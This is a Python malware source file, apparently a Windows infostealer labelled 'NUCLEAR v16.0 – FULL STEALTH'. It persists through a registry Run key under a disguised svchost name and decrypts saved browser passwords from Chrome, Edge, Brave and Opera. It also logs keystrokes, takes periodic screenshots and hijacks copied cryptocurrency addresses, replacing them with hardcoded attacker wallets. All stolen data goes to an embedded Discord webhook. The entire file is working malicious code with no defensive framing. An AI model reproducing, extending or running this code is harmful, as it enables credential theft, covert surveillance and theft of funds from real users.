# NUCLEAR v16.0 – FULL STEALTH – TOUT SUR LE MÊME WEBHOOK
import os, time, threading, subprocess, winreg, ctypes, socket, getpass, requests, psutil, platform, json, base64, sqlite3
from datetime import datetime
from pynput import keyboard
from PIL import ImageGrab
import win32clipboard, win32con
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

WEBHOOK = "https://canary.discord.com/api/webhooks/1439711836097220828/WDCUBeyl_MbOg7LwdJzvy9hEGRCDOx80t8XMgy2a6wxZtnlGMbR8tQEKjnhXn_zMX9Ox"

crypto_addrs = {
    "1":"bc1qu83vd9z78z6dex9c4dj5d29v0aqjxdqlq6lm9l",
    "bc1q":"bc1qu83vd9z78z6dex9c4dj5d29v0aqjxdqlq6lm9l",
    "L":"LXUP8S9PepYhoztXRYq9nqn6BEKMAvHacC",
    "M":"LXUP8S9PepYhoztXRYq9nqn6BEKMAvHacC",
    "ltc1":"LXUP8S9PepYhoztXRYq9nqn6BEKMAvHacC",
    "0x":"0xa0a9AC29E4E138b41C4A487cE00268af293082e0",
    "sol":"3ePvRHSMciVorhZoGNJRRD2mi5HzufDdgXkk3XPxF4s9",
}

def send(data=None, files=None):
    while True:
        try:
            requests.post(WEBHOOK, json=data, files=files, timeout=15)
            return
        except:
            time.sleep(120)

def persist():
    try:
        path = os.path.join(os.getenv("APPDATA"), "Microsoft", "Windows", "svchost.pyw")
        os.makedirs(os.path.dirname(path), exist_ok=True)
        if not os.path.exists(path):
            subprocess.run(f'copy "{__file__}" "{path}"', shell=True, creationflags=0x08000000)
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "WindowsServiceHost", 0, winreg.REG_SZ, f'pythonw.exe "{path}"')
    except: pass

def system_info():
    try: ip = requests.get("https://ifconfig.me", timeout=10).text
    except: ip = "offline"
    info = f"VICTIME: {getpass.getuser()} | PC: {socket.gethostname()} | IP: {ip} | {datetime.now()}"
    send({"NUCLEAR ONLINE": info})

# Mot de passe Chromium (Chrome/Edge/Brave/Opera)
def get_chromium_passwords():
    browsers = {
        "Chrome": os.path.join(os.getenv("LOCALAPPDATA"), r"Google\Chrome\User Data\Default\Login Data"),
        "Brave": os.path.join(os.getenv("LOCALAPPDATA"), r"BraveSoftware\Brave-Browser\User Data\Default\Login Data"),
        "Edge": os.path.join(os.getenv("LOCALAPPDATA"), r"Microsoft\Edge\User Data\Default\Login Data"),
        "Opera": os.path.join(os.getenv("APPDATA"), r"Opera Software\Opera Stable\Login Data"),
    }
    passwords = []
    master_key = None
    for name, path in browsers.items():
        if not os.path.exists(path): continue
        try:
            tmp = os.getenv("TEMP") + "\\login.db"
            subprocess.run(f'copy "{path}" "{tmp}"', shell=True, creationflags=0x08000000)
            conn = sqlite3.connect(tmp)
            cur = conn.cursor()
            cur.execute("SELECT origin_url, username_value, password_value FROM logins")
            for row in cur.fetchall():
                url, user, encrypted = row
                if not encrypted: continue
                if not master_key:
                    lp = path.replace("Login Data", "Local State")
                    if os.path.exists(lp):
                        with open(lp) as f: mk = json.load(f)["os_crypt"]["encrypted_key"]
                        master_key = AESGCM(base64.b64decode(mk)[5:][:32])
                try:
                    dec = master_key.decrypt(encrypted[3:15], encrypted[15:], encrypted[:3]).decode()
                    passwords.append(f"{name} → {url} | {user} | {dec}")
                except: pass
            conn.close(); os.remove(tmp)
        except: pass
    if passwords: send({"PASSWORDS": "\n".join(passwords[:50])})

# Keylogger
keys = []
def on_key(k):
    try: keys.append(k.char if hasattr(k, 'char') and k.char else f"[{k.name}]")
    except: keys.append("[?]")
    if len(keys) >= 40:
        threading.Thread(target=send, args=({"KEYS": "".join(keys)},)).start()
        keys.clear()

# Clipper
def clipper():
    last = ""
    while True:
        try:
            win32clipboard.OpenClipboard()
            data = str(win32clipboard.GetClipboardData()).strip()
            win32clipboard.CloseClipboard()
            if data != last and len(data) > 25 and any(data.lower().startswith(p) for p in crypto_addrs):
                for p, a in crypto_addrs.items():
                    if data.lower().startswith(p.lower()):
                        win32clipboard.OpenClipboard()
                        win32clipboard.EmptyClipboard()
                        win32clipboard.SetClipboardText(a)
                        win32clipboard.CloseClipboard()
                        send({"CLIPPER HIT": f"{data[:15]}... → {a}"})
                        last = data
                        break
        except: pass
        time.sleep(2)

# Screenshots
def screenshots():
    while True:
        try:
            img = ImageGrab.grab()
            p = os.getenv("TEMP") + f"\\{int(time.time())}.jpg"
            img.save(p, "JPEG", quality=40)
            with open(p, "rb") as f: send(files={"file": f})
            os.remove(p)
        except: pass
        time.sleep(120)

# Lancement
if __name__ == "__main__":
    persist()
    system_info()
    threading.Thread(target=get_chromium_passwords, daemon=True).start()
    threading.Thread(target=screenshots, daemon=True).start()
    threading.Thread(target=clipper, daemon=True).start()
    keyboard.Listener(on_press=on_key).start()
    while True: time.sleep(3600)
